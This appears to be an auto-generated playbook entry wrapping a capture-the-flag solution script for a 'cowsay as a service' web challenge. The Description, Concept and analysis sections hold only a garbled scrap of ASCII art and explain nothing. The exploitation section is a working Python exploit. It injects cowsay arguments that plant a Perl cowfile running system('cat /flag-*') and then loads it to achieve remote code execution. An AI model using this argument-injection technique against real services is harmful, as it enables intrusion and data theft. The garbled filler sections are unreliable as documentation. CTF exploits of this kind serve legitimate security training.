# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BC55687FC3556495`
> Repository: jesusgavancho/my-ctf-challenges
> Original path: challenges/202409_AlpacaHack_Round_2/web/caas/solution/solve.py
> Source: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202409_AlpacaHack_Round_2/web/caas/solution/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** My CTF Challenges
**Difficulty:** 

## Description

./{uuid}: ```perl ___________________________  --------------------------- \ \____ /@    ~-. \/ __ .- | // //  @ ````

## Concept

./{uuid}: ```perl ___________________________  --------------------------- \ \____ /@    ~-. \/ __ .- | // //  @ ````

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- web_exploitation

## Phases

### analysis: Review the documented script

./{uuid}: ```perl ___________________________  --------------------------- \ \____ /@    ~-. \/ __ .- | // //  @ ````

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
import os
import httpx
from urllib.parse import quote

HOST = os.getenv("HOST", "localhost")
PORT = int(os.getenv("PORT", 3000))

client = httpx.Client(base_url=f"http://{HOST}:{PORT}")

def cowsay(messages: list[str]) -> str:
  uuid = client.get(f"/say?{"&".join([f"message[]={quote(m)}" for m in messages])}").json()["uuid"]
  return uuid

messages = ["-f", "suse", 'system("cat /flag-*"); s@']
uuid = cowsay(messages)
print(f"{uuid = }")

# ./{uuid}:
# ```perl
#  ___________________________
# 
#  ---------------------------
#   \
#    \____
#   /@    ~-.
#   \/ __ .- |
#    // //  @
# ````

messages = ["-f", f"./{uuid}", "RCE with Cowsay Assistance!"]
uuid = cowsay(messages)
out = client.get(f"/out/{uuid}").text
print(out)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `jesusgavancho/my-ctf-challenges`
- Path: `challenges/202409_AlpacaHack_Round_2/web/caas/solution/solve.py`
- Commit: `325bbde6aaf1b2b2d07f3ddedf734094af81ec94`
- URL: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202409_AlpacaHack_Round_2/web/caas/solution/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
